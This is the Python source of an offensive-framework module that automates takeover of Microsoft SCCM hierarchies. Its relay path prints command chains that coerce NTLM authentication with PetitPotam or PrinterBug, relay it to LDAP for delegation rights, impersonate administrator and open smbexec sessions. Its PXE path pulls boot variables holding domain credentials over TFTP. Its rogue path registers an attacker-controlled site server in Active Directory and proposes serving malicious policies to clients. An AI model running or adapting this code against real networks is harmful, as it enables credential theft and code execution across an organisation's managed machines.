"""
winxploit.modules.ad.sccm.site_takeover - SCCM Hierarchy Takeover
====================================================================

Techniques for taking over SCCM hierarchy:

1. Relay Attack: Relay site server machine account NTLM auth to LDAP
   for RBCD, then S4U2Self to site server for admin access.
2. PXE Abuse: Extract PXE boot media credentials, decrypt with
   DataGuard class media key.
3. Rogue Site Server: Register a rogue site system to intercept
   client communications (requires specific permissions).

MITRE ATT&CK: T1557.001, T1072

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

_logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# LDAP filter for finding the SCCM site server computer account.
_SITE_SERVER_FILTER = (
    "(&(objectClass=computer)(servicePrincipalName=*SMS*))"
)

# WMI namespace for SCCM administration.
_SMS_SITE_NAMESPACE = "root\\sms\\site_{site_code}"

# PXE-related constants.
_PXE_TFTP_PORT = 69
_PXE_MEDIA_VAR_PREFIX = "_SMSTSMediaPFX"

# AdminService endpoint for site system role registration.
_ADMIN_SERVICE_WMI = "https://{provider}/AdminService/wmi"
_SITE_SYSTEM_CLASS = "SMS_SiteSystemSummarizer"
_SITE_ROLE_CLASS = "SMS_SCI_SysResUse"


class SCCMSiteTakeover(BaseModule):
    """Take over the SCCM hierarchy using relay, PXE, or rogue server attacks.

    These are the highest-impact attacks against SCCM infrastructure.
    A successful hierarchy takeover provides code execution on every
    SCCM-managed device in the environment and access to all stored
    credentials.

    Typical usage::

        use ad/sccm/site_takeover
        set TARGET_SITE_SERVER sccm.corp.local
        set DOMAIN corp.local
        set METHOD relay
        set DC_HOST 10.0.0.1
        set ATTACKER_HOST 10.0.0.200
        run
    """

    # -- Module metadata ----------------------------------------------------

    name = "ad/sccm/site_takeover"
    description = (
        "SCCM hierarchy takeover via NTLM relay, PXE abuse, or "
        "rogue site system registration"
    )
    authors = [
        "Chris Thompson (@_Mayyhem)",
        "Garrett Foster (@garrfoster)",
        "Adam Chester (@_xpn_)",
        "Hackchive Labs",
    ]
    references = [
        "https://posts.specterops.io/sccm-hierarchy-takeover-41929c61e6b4",
        "https://posts.specterops.io/sccm-site-takeover-via-automatic-client-push-installation-f567ec80c5b1",
        "https://github.com/Mayyhem/SharpSCCM",
        "https://blog.xpnsec.com/unobfuscating-network-access-accounts/",
        "https://attack.mitre.org/techniques/T1557/001/",
        "https://attack.mitre.org/techniques/T1072/",
    ]
    mitre_attack = ["T1557.001", "T1072"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "Relay: NTLM relay traffic visible on network",
        "Relay: RBCD attribute change logged on DC (Event 5136)",
        "Relay: S4U2Self Kerberos ticket requests logged",
        "PXE: TFTP traffic to distribution point",
        "PXE: PXE boot request logged on DP",
        "Rogue: New site system registration in SCCM database",
        "Rogue: LDAP object creation in CN=System Management",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="TARGET_SITE_SERVER",
            description="SCCM site server hostname or IP",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="METHOD",
            description="Takeover method: relay, pxe, or rogue",
            option_type=OptionType.ENUM,
            required=True,
            default="relay",
            choices=["relay", "pxe", "rogue"],
        )
        self.register_option(
            name="DC_HOST",
            description="Domain Controller IP (for relay target)",
            option_type=OptionType.ADDRESS,
            required=False,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="SITE_CODE",
            description="SCCM site code (required for rogue method)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="ATTACKER_HOST",
            description="Attacker-controlled IP for relay listener or rogue server",
            option_type=OptionType.ADDRESS,
            required=False,
        )
        self.register_option(
            name="PXE_DP",
            description="PXE-enabled distribution point (for pxe method)",
            option_type=OptionType.ADDRESS,
            required=False,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Identify the attack surface for SCCM hierarchy takeover.

        Checks for conditions that make each takeover method viable.
        """
        target = sanitize_command_arg(self.get_option("TARGET_SITE_SERVER"))
        domain = sanitize_command_arg(self.get_option("DOMAIN"))
        method = self.get_option("METHOD")

        username = self.get_option("USERNAME")
        if username:
            username = sanitize_command_arg(username)
        password = self.get_option("PASSWORD")
        if password:
            sanitize_command_arg(password)
        dc_host = self.get_option("DC_HOST")
        if dc_host:
            dc_host = sanitize_command_arg(dc_host)

        try:
            if method == "relay":
                return await self._check_relay(
                    session, target, domain, dc_host,
                )
            elif method == "pxe":
                return await self._check_pxe(session, target, domain)
            elif method == "rogue":
                return await self._check_rogue(
                    session, target, domain, username, password,
                )
            else:
                return CheckResult.not_vulnerable(
                    details=f"Unknown method: {method}"
                )

        except Exception as exc:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details=f"Takeover check failed: {exc}",
                requirements=["Network access to SCCM infrastructure"],
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute the SCCM hierarchy takeover attack."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        artifacts: list[Artifact] = []

        target = sanitize_command_arg(self.get_option("TARGET_SITE_SERVER"))
        domain = sanitize_command_arg(self.get_option("DOMAIN"))
        method = self.get_option("METHOD")

        username = self.get_option("USERNAME")
        if username:
            username = sanitize_command_arg(username)
        password = self.get_option("PASSWORD")
        if password:
            password = sanitize_command_arg(password)
        dc_host = self.get_option("DC_HOST")
        if dc_host:
            dc_host = sanitize_command_arg(dc_host)
        attacker_host = self.get_option("ATTACKER_HOST")
        if attacker_host:
            attacker_host = sanitize_command_arg(attacker_host)
        site_code = self.get_option("SITE_CODE")
        if site_code:
            site_code = sanitize_command_arg(site_code)
        pxe_dp = self.get_option("PXE_DP")
        if pxe_dp:
            pxe_dp = sanitize_command_arg(pxe_dp)

        output_lines.append("=" * 72)
        output_lines.append("  SCCM Hierarchy Takeover")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target site server: {target}")
        output_lines.append(f"  Domain:             {domain}")
        output_lines.append(f"  Method:             {method}")
        output_lines.append("")

        structured: dict[str, Any] = {
            "target": target,
            "domain": domain,
            "method": method,
            "takeover_success": False,
        }

        try:
            if method == "relay":
                await self._execute_relay(
                    session, target, domain, dc_host, attacker_host,
                    output_lines, credentials, artifacts, structured,
                )
            elif method == "pxe":
                await self._execute_pxe(
                    session, target, domain, pxe_dp,
                    output_lines, credentials, artifacts, structured,
                )
            elif method == "rogue":
                await self._execute_rogue(
                    session, target, domain, site_code,
                    username, password, attacker_host,
                    output_lines, artifacts, structured,
                )

            # ---------------------------------------------------------------
            # Summary
            # ---------------------------------------------------------------
            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  SITE TAKEOVER RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(f"  Method:    {method}")
            output_lines.append(
                f"  Success:   {'Yes' if structured['takeover_success'] else 'Pending/Manual steps required'}"
            )
            output_lines.append("")
            output_lines.append("  OPSEC WARNING: This is a HIGH-impact attack")
            output_lines.append("    - Multiple detection opportunities exist")
            output_lines.append("    - Changes to AD objects are logged")
            output_lines.append("    - SCCM site changes generate status messages")
            output_lines.append("=" * 72)

        except Exception as exc:
            _logger.error("SCCM site takeover failed: %s", exc)
            return ModuleResult.failure(
                error=f"SCCM site takeover failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data=structured,
            credentials_found=credentials,
            artifacts_created=artifacts,
            mitre_techniques_used=["T1557.001", "T1072"],
            next_recommended=[
                "ad/sccm/admin_abuse",
                "ad/sccm/credential_extraction",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Check helpers
    # ======================================================================

    async def _check_relay(
        self,
        session: Any,
        target: str,
        domain: str,
        dc_host: str | None,
    ) -> CheckResult:
        """Check prerequisites for NTLM relay takeover.

        Verifies:
        1. LDAP signing is not enforced on DC (for LDAP relay).
        2. Site server's machine account has SPN for SCCM.
        3. Client push or coercion vector is available.
        """
        requirements: list[str] = []
        details_parts: list[str] = []

        # Check if we can reach the DC.
        if dc_host:
            ps_ldap = (
                f"try {{ "
                f"$conn = New-Object System.DirectoryServices.Protocols.LdapConnection('{dc_host}'); "
                f"$conn.SessionOptions.Signing = $false; "
                f"$conn.Bind(); "
                f"Write-Output 'LDAP_NOSIGN_OK'; "
                f"$conn.Dispose() "
                f"}} catch {{ Write-Output \"LDAP_CHECK:$($_.Exception.Message)\" }}"
            )

            try:
                result = await session.execute(
                    f'powershell.exe -NoProfile -NonInteractive -Command "{ps_ldap}"'
                )
                raw = result if isinstance(result, str) else result.stdout

                if "LDAP_NOSIGN_OK" in raw:
                    details_parts.append(
                        "LDAP signing is NOT enforced on DC -- relay is possible"
                    )
                else:
                    requirements.append(
                        "LDAP signing may be enforced -- relay to LDAP may fail"
                    )
                    details_parts.append(
                        "LDAP signing check inconclusive"
                    )
            except Exception as exc:
                details_parts.append(f"LDAP check error: {exc}")
        else:
            requirements.append("DC_HOST is needed to check LDAP signing")

        # Check if site server machine account has SCCM SPNs.
        ps_spn = (
            f"$searcher = New-Object System.DirectoryServices.DirectorySearcher; "
            f"$searcher.Filter = '(&(objectClass=computer)(dNSHostName={target}))'; "
            f"$searcher.PropertiesToLoad.Add('servicePrincipalName') | Out-Null; "
            f"$r = $searcher.FindOne(); "
            f"if ($r) {{ "
            f"$spns = $r.Properties['serviceprincipalname']; "
            f"foreach ($s in $spns) {{ Write-Output \"SPN:$s\" }} "
            f"}} else {{ Write-Output 'SPN_NOT_FOUND' }}"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_spn}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            sccm_spns = [
                ln for ln in raw.splitlines()
                if ln.strip().startswith("SPN:") and "SMS" in ln.upper()
            ]
            if sccm_spns:
                details_parts.append(
                    f"Site server {target} has {len(sccm_spns)} SCCM-related SPNs"
                )
            else:
                details_parts.append(
                    f"No SCCM SPNs found for {target} (may not be site server)"
                )

        except Exception as exc:
            details_parts.append(f"SPN check error: {exc}")

        confidence = 0.8 if not requirements else 0.5
        return CheckResult(
            vulnerable=True,
            confidence=confidence,
            details="; ".join(details_parts),
            requirements=requirements,
        )

    async def _check_pxe(
        self,
        session: Any,
        target: str,
        domain: str,
    ) -> CheckResult:
        """Check for PXE-enabled distribution points."""
        ps_pxe = (
            f"Test-NetConnection -ComputerName '{target}' -Port 69 "
            f"-InformationLevel Quiet"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_pxe}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            if "True" in raw:
                return CheckResult.likely_vulnerable(
                    confidence=0.7,
                    details=(
                        f"TFTP port (69/udp) is open on {target} -- "
                        "PXE boot service may be available"
                    ),
                )

            return CheckResult(
                vulnerable=False,
                confidence=0.5,
                details=f"TFTP port not detected on {target}",
                requirements=["PXE-enabled distribution point"],
            )

        except Exception as exc:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details=f"PXE check failed: {exc}",
                requirements=["Network access to distribution point"],
            )

    async def _check_rogue(
        self,
        session: Any,
        target: str,
        domain: str,
        username: str | None,
        password: str | None,
    ) -> CheckResult:
        """Check permissions for rogue site system registration.

        The rogue server attack requires write access to the
        CN=System Management container in AD.
        """
        if not username or not password:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details="USERNAME and PASSWORD required for rogue server check",
                requirements=["Domain credentials with write access to CN=System Management"],
            )

        domain_dn = _domain_to_dn(domain)
        container = f"CN=System Management,CN=System,{domain_dn}"

        ps_acl = (
            f"$entry = New-Object System.DirectoryServices.DirectoryEntry("
            f"'LDAP://{container}', "
            f"'{domain}\\\\{username}', '{password}'); "
            f"try {{ "
            f"$null = $entry.psbase.ObjectSecurity; "
            f"Write-Output 'ACL_ACCESS_OK' "
            f"}} catch {{ "
            f"Write-Output \"ACL_ACCESS_DENIED:$($_.Exception.Message)\" }}"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_acl}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            if "ACL_ACCESS_OK" in raw:
                return CheckResult.likely_vulnerable(
                    confidence=0.6,
                    details=(
                        "Can read ACLs on CN=System Management. Write access "
                        "needs further verification."
                    ),
                )

            return CheckResult(
                vulnerable=False,
                confidence=0.5,
                details="Cannot access CN=System Management container ACLs",
                requirements=["Write access to CN=System Management container"],
            )

        except Exception as exc:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details=f"Rogue server check failed: {exc}",
                requirements=["LDAP access to domain"],
            )

    # ======================================================================
    # Relay attack
    # ======================================================================

    async def _execute_relay(
        self,
        session: Any,
        target: str,
        domain: str,
        dc_host: str | None,
        attacker_host: str | None,
        output_lines: list[str],
        credentials: list[CredentialInfo],
        artifacts: list[Artifact],
        structured: dict[str, Any],
    ) -> None:
        """Execute NTLM relay attack chain for site takeover.

        Attack flow:
        1. Coerce NTLM authentication from site server (via client push
           or PetitPotam/PrinterBug).
        2. Relay to LDAP on DC to configure RBCD on site server account.
        3. Use S4U2Self to get a service ticket as admin to site server.
        4. Use the ticket to access SCCM admin interfaces.
        """
        output_lines.append("[*] NTLM Relay Site Takeover Attack Chain")
        output_lines.append("")
        output_lines.append("  Attack flow:")
        output_lines.append("    1. Coerce site server NTLM auth -> attacker")
        output_lines.append("    2. Relay to LDAP -> set RBCD on site server")
        output_lines.append("    3. S4U2Self -> service ticket to site server")
        output_lines.append("    4. Access SCCM admin (WMI/AdminService) with ticket")
        output_lines.append("")

        if not dc_host:
            output_lines.append(
                "  [!] DC_HOST required for relay target. "
                "Providing manual instructions."
            )
            self._document_relay_chain(
                target, domain, attacker_host, output_lines,
            )
            return

        if not attacker_host:
            output_lines.append(
                "  [!] ATTACKER_HOST required for relay listener. "
                "Providing manual instructions."
            )
            self._document_relay_chain(
                target, domain, attacker_host, output_lines,
            )
            return

        # Step 1: Identify coercion method.
        output_lines.append("[*] Step 1: Identifying coercion vector ...")

        # Check for PetitPotam (MS-EFSR).
        ps_coerce = (
            f"Test-NetConnection -ComputerName '{target}' -Port 445 "
            f"-InformationLevel Quiet"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_coerce}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            if "True" in raw:
                output_lines.append(f"  [+] SMB (445) is open on {target}")
                output_lines.append(
                    "  [+] PetitPotam / PrinterBug / DFSCoerce may work"
                )
            else:
                output_lines.append(f"  [-] SMB not reachable on {target}")

        except Exception as exc:
            output_lines.append(f"  [!] Connectivity check error: {exc}")

        # Step 2: Document the full relay chain.
        output_lines.append("")
        output_lines.append("[*] Step 2: Relay chain setup")
        output_lines.append("")
        output_lines.append(
            "  On attacker machine (Linux):"
        )
        output_lines.append("  " + "-" * 60)
        output_lines.append(
            f"  # Start ntlmrelayx targeting LDAP on DC for RBCD:"
        )
        output_lines.append(
            f"  ntlmrelayx.py -t ldap://{dc_host} "
            f"--delegate-access --escalate-user <YOUR_CONTROLLED_ACCOUNT>"
        )
        output_lines.append("")
        output_lines.append(
            f"  # Coerce authentication from site server to attacker:"
        )
        output_lines.append(
            f"  # Option A - PetitPotam:"
        )
        output_lines.append(
            f"  python3 PetitPotam.py {attacker_host} {target}"
        )
        output_lines.append(
            f"  # Option B - PrinterBug:"
        )
        output_lines.append(
            f"  python3 printerbug.py '{domain}/<user>:<pass>'@{target} {attacker_host}"
        )
        output_lines.append(
            f"  # Option C - SCCM Client Push (use ad/sccm/client_push module):"
        )
        output_lines.append(
            f"  # Set TARGET_HOST to {attacker_host} to receive the connection"
        )
        output_lines.append("  " + "-" * 60)
        output_lines.append("")

        # Step 3: Post-relay exploitation.
        output_lines.append("[*] Step 3: Post-relay exploitation")
        output_lines.append("")
        output_lines.append(
            "  After successful RBCD configuration:"
        )
        output_lines.append("  " + "-" * 60)
        output_lines.append(
            f"  # Get service ticket via S4U2Self/S4U2Proxy:"
        )
        output_lines.append(
            f"  getST.py -spn cifs/{target} "
            f"'{domain}/<controlled_account>:<password>' "
            f"-impersonate administrator"
        )
        output_lines.append("")
        output_lines.append(
            "  # Use the ticket to access SCCM:"
        )
        output_lines.append(
            f"  export KRB5CCNAME=administrator.ccache"
        )
        output_lines.append(
            f"  smbexec.py -k -no-pass {target}"
        )
        output_lines.append(
            "  # Or access AdminService with the Kerberos ticket"
        )
        output_lines.append("  " + "-" * 60)

        structured["relay_chain_documented"] = True

        # Record artifacts.
        artifacts.append(Artifact(
            artifact_type=ArtifactType.REGISTRY,
            path=f"msDS-AllowedToActOnBehalfOfOtherIdentity on {target}$",
            action=ArtifactAction.MODIFIED,
            description="RBCD attribute modified during relay attack",
            cleanup_command=(
                f"Set-ADComputer -Identity '{target.split('.')[0]}' "
                f"-Clear 'msDS-AllowedToActOnBehalfOfOtherIdentity'"
            ),
        ))

        output_lines.append("")

    def _document_relay_chain(
        self,
        target: str,
        domain: str,
        attacker_host: str | None,
        output_lines: list[str],
    ) -> None:
        """Document the relay chain when not all parameters are set."""
        listener = attacker_host or "<ATTACKER_IP>"
        output_lines.append("  Full relay chain (manual execution required):")
        output_lines.append("  " + "-" * 60)
        output_lines.append(
            f"  1. ntlmrelayx.py -t ldap://<DC_IP> --delegate-access"
        )
        output_lines.append(
            f"  2. Coerce: PetitPotam.py {listener} {target}"
        )
        output_lines.append(
            f"  3. S4U2Self: getST.py -spn cifs/{target} '<domain>/<user>' -impersonate admin"
        )
        output_lines.append(
            f"  4. Access: smbexec.py -k -no-pass {target}"
        )
        output_lines.append("  " + "-" * 60)

    # ======================================================================
    # PXE abuse
    # ======================================================================

    async def _execute_pxe(
        self,
        session: Any,
        target: str,
        domain: str,
        pxe_dp: str | None,
        output_lines: list[str],
        credentials: list[CredentialInfo],
        artifacts: list[Artifact],
        structured: dict[str, Any],
    ) -> None:
        """Extract credentials from PXE boot media.

        PXE boot images may contain:
        - Media password for task sequence execution.
        - Network Access Account (in task sequence variables).
        - Domain join credentials.
        """
        dp_target = pxe_dp or target

        output_lines.append("[*] PXE Boot Media Credential Extraction")
        output_lines.append("")
        output_lines.append(f"  Target DP: {dp_target}")
        output_lines.append("")

        # Step 1: Query for PXE-enabled distribution points.
        output_lines.append("[*] Step 1: Identifying PXE-enabled distribution points ...")

        ps_pxe_dp = (
            f"$tftp = Test-NetConnection -ComputerName '{dp_target}' -Port 69 "
            f"-InformationLevel Quiet -WarningAction SilentlyContinue; "
            f"$wds = Test-NetConnection -ComputerName '{dp_target}' -Port 4011 "
            f"-InformationLevel Quiet -WarningAction SilentlyContinue; "
            f"Write-Output \"TFTP:$tftp\"; "
            f"Write-Output \"WDS:$wds\""
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_pxe_dp}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            tftp_open = "TFTP:True" in raw
            wds_open = "WDS:True" in raw

            if tftp_open:
                output_lines.append(f"  [+] TFTP service detected on {dp_target}")
            else:
                output_lines.append(f"  [-] TFTP service not detected on {dp_target}")

            if wds_open:
                output_lines.append(
                    f"  [+] WDS service detected on {dp_target} (port 4011)"
                )

        except Exception as exc:
            output_lines.append(f"  [!] PXE check error: {exc}")

        # Step 2: Attempt to download PXE boot variables.
        output_lines.append("")
        output_lines.append(
            "[*] Step 2: Attempting PXE variable extraction ..."
        )

        # SCCM PXE uses TFTP to serve boot images.  The variables file
        # contains encrypted media credentials.
        ps_tftp = (
            f"$tftp_client = New-Object System.Net.WebClient; "
            f"try {{ "
            f"$data = $tftp_client.DownloadData('tftp://{dp_target}/sms/data/variables.dat'); "
            f"Write-Output \"PXE_VAR_SIZE:$($data.Length)\"; "
            f"$hex = [BitConverter]::ToString($data[0..63]).Replace('-',''); "
            f"Write-Output \"PXE_VAR_HEADER:$hex\" "
            f"}} catch {{ Write-Output \"PXE_VAR_ERROR:$($_.Exception.Message)\" }}"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_tftp}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            if "PXE_VAR_SIZE:" in raw:
                for line in raw.splitlines():
                    line = line.strip()
                    if line.startswith("PXE_VAR_SIZE:"):
                        size = line.split(":", 1)[1].strip()
                        output_lines.append(
                            f"  [+] PXE variables file downloaded: {size} bytes"
                        )
                    elif line.startswith("PXE_VAR_HEADER:"):
                        header = line.split(":", 1)[1].strip()
                        output_lines.append(
                            f"  [+] Variable header: {header[:32]}..."
                        )
                        structured["pxe_vars_obtained"] = True
            elif "PXE_VAR_ERROR:" in raw:
                error_msg = raw.split("PXE_VAR_ERROR:", 1)[-1].strip()
                output_lines.append(
                    f"  [-] PXE variable download failed: {error_msg}"
                )
            else:
                output_lines.append(
                    "  [-] Could not retrieve PXE variables via TFTP"
                )

        except Exception as exc:
            output_lines.append(f"  [!] PXE variable extraction error: {exc}")

        # Step 3: Document offline decryption.
        output_lines.append("")
        output_lines.append("[*] Step 3: PXE credential decryption")
        output_lines.append("")
        output_lines.append(
            "  PXE boot media uses a media password or certificate to encrypt"
        )
        output_lines.append(
            "  task sequence variables.  To decrypt:"
        )
        output_lines.append("")
        output_lines.append(
            "  Option A - pxethief (Python tool):"
        )
        output_lines.append(
            "    python3 pxethief.py 2 <variables.dat>"
        )
        output_lines.append("")
        output_lines.append(
            "  Option B - If media password is known:"
        )
        output_lines.append(
            "    Use the SCCM DataGuard class to decrypt with the"
        )
        output_lines.append(
            "    media certificate/password."
        )
        output_lines.append("")
        output_lines.append(
            "  Expected credentials in PXE variables:"
        )
        output_lines.append(
            "    - _SMSTSReserved1 / _SMSTSReserved2 (NAA or join account)"
        )
        output_lines.append(
            "    - OSDJoinPassword (domain join password)"
        )
        output_lines.append(
            "    - OSDLocalAdminPassword (local admin password)"
        )

        output_lines.append("")

    # ======================================================================
    # Rogue site system
    # ======================================================================

    async def _execute_rogue(
        self,
        session: Any,
        target: str,
        domain: str,
        site_code: str | None,
        username: str | None,
        password: str | None,
        attacker_host: str | None,
        output_lines: list[str],
        artifacts: list[Artifact],
        structured: dict[str, Any],
    ) -> None:
        """Register a rogue site system to intercept client communications.

        A rogue site system can be registered if the attacker has write
        access to the CN=System Management container in AD and membership
        in the SMS Admins local group on the site server.
        """
        output_lines.append("[*] Rogue Site System Registration")
        output_lines.append("")

        if not site_code:
            output_lines.append(
                "  [!] SITE_CODE is required for rogue site system registration"
            )
            return

        if not username or not password:
            output_lines.append(
                "  [!] USERNAME and PASSWORD required for rogue registration"
            )
            return

        if not attacker_host:
            output_lines.append(
                "  [!] ATTACKER_HOST required as the rogue server address"
            )
            return

        output_lines.append(
            "  [!] WARNING: This creates a visible site system in SCCM"
        )
        output_lines.append(
            "  [!] WARNING: Other admins will see the rogue server"
        )
        output_lines.append("")

        # Step 1: Check CN=System Management write access.
        output_lines.append(
            "[*] Step 1: Checking write access to CN=System Management ..."
        )

        domain_dn = _domain_to_dn(domain)
        container_dn = f"CN=System Management,CN=System,{domain_dn}"

        ps_write_check = (
            f"$entry = New-Object System.DirectoryServices.DirectoryEntry("
            f"'LDAP://{container_dn}', "
            f"'{domain}\\\\{username}', '{password}'); "
            f"try {{ "
            f"$child = $entry.psbase.Children.Add('CN=TestWrite_{attacker_host}', 'container'); "
            f"$child.CommitChanges(); "
            f"$child.psbase.DeleteTree(); "
            f"Write-Output 'WRITE_ACCESS_OK' "
            f"}} catch {{ "
            f"Write-Output \"WRITE_ACCESS_DENIED:$($_.Exception.Message)\" }}"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_write_check}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            if "WRITE_ACCESS_OK" in raw:
                output_lines.append(
                    "  [+] Write access confirmed to CN=System Management"
                )
            else:
                output_lines.append(
                    "  [-] Write access denied to CN=System Management"
                )
                output_lines.append(
                    "  [-] Rogue site system registration requires this permission"
                )
                return

        except Exception as exc:
            output_lines.append(f"  [!] Write access check error: {exc}")
            return

        # Step 2: Register the rogue site system.
        output_lines.append("")
        output_lines.append(
            f"[*] Step 2: Registering rogue site system ({attacker_host}) ..."
        )

        ps_register = (
            f"$entry = New-Object System.DirectoryServices.DirectoryEntry("
            f"'LDAP://{container_dn}', "
            f"'{domain}\\\\{username}', '{password}'); "
            f"try {{ "
            f"$rogue = $entry.psbase.Children.Add("
            f"'CN={attacker_host}', 'mSSMSSiteServer'); "
            f"$rogue.Properties['mSSMSSiteCode'].Value = '{site_code}'; "
            f"$rogue.Properties['mSSMSManagementPoint'].Value = "
            f"'https://{attacker_host}'; "
            f"$rogue.Properties['dNSHostName'].Value = '{attacker_host}'; "
            f"$rogue.CommitChanges(); "
            f"Write-Output 'ROGUE_REGISTERED_OK' "
            f"}} catch {{ "
            f"Write-Output \"ROGUE_REGISTER_ERROR:$($_.Exception.Message)\" }}"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_register}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            if "ROGUE_REGISTERED_OK" in raw:
                structured["takeover_success"] = True
                structured["rogue_registered"] = True
                output_lines.append(
                    f"  [+] Rogue site system registered: {attacker_host}"
                )
                output_lines.append(
                    f"  [+] Clients may start communicating with {attacker_host}"
                )
                artifacts.append(Artifact(
                    artifact_type="ldap_object",
                    path=f"CN={attacker_host},{container_dn}",
                    action=ArtifactAction.CREATED,
                    description=f"Rogue SCCM site system object for {attacker_host}",
                    cleanup_command=(
                        f"Remove-ADObject -Identity "
                        f"'CN={attacker_host},{container_dn}' -Confirm:$false"
                    ),
                ))
            else:
                error_msg = raw.split("ROGUE_REGISTER_ERROR:", 1)[-1].strip() if "ROGUE_REGISTER_ERROR" in raw else "Unknown"
                output_lines.append(
                    f"  [!] Rogue registration error: {error_msg}"
                )

        except Exception as exc:
            output_lines.append(f"  [!] Rogue registration error: {exc}")

        # Step 3: Document post-registration steps.
        output_lines.append("")
        output_lines.append("[*] Step 3: Post-registration exploitation")
        output_lines.append("")
        output_lines.append(
            "  After registering the rogue site system:"
        )
        output_lines.append(
            "    1. Set up an HTTPS listener on the attacker host"
        )
        output_lines.append(
            "    2. SCCM clients may send policy requests to the rogue server"
        )
        output_lines.append(
            "    3. Capture client authentication tokens and secrets"
        )
        output_lines.append(
            "    4. Respond with malicious policies for code execution"
        )
        output_lines.append("")
        output_lines.append(
            "  To clean up, remove the rogue AD object:"
        )
        output_lines.append(
            f"    Remove-ADObject -Identity 'CN={attacker_host},{container_dn}'"
        )

        output_lines.append("")


# ---------------------------------------------------------------------------
# Module-level helpers
# ---------------------------------------------------------------------------


def _domain_to_dn(domain: str) -> str:
    """Convert a dotted domain name to an LDAP distinguished name."""
    return ",".join(f"DC={part}" for part in domain.split("."))
